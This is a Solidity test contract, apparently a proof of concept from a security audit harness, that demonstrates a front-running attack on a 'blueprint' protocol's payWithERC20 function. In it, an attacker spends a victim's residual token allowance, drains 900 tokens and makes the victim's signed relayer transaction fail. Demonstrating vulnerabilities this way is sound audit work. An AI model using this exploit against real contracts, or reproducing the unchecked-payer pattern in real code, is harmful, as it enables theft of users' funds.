// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9104_L07_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xBAD);
        address relayer = vm.addr(0xC0FFEE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);

        // Victim approves the protocol for more than the current cost (residual allowance).
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim signs a createAgentWithTokenWithSig meta-transaction for a relayer.
        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xB0B, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker front-runs the pending relayer tx and spends the residual allowance.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);

        // Relayer's signed tx now fails because the allowance was drained.
        vm.prank(relayer);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
                projectId, proposal, address(0), serverURL, address(mockToken), sig
            )
        );
        assertFalse(ok, "relayer tx unexpectedly succeeded");

        assertEq(mockToken.balanceOf(attacker), 900e18, "attacker did not drain residual allowance");
        assertEq(mockToken.balanceOf(victim), 100e18, "victim balance unexpected");
    }
}

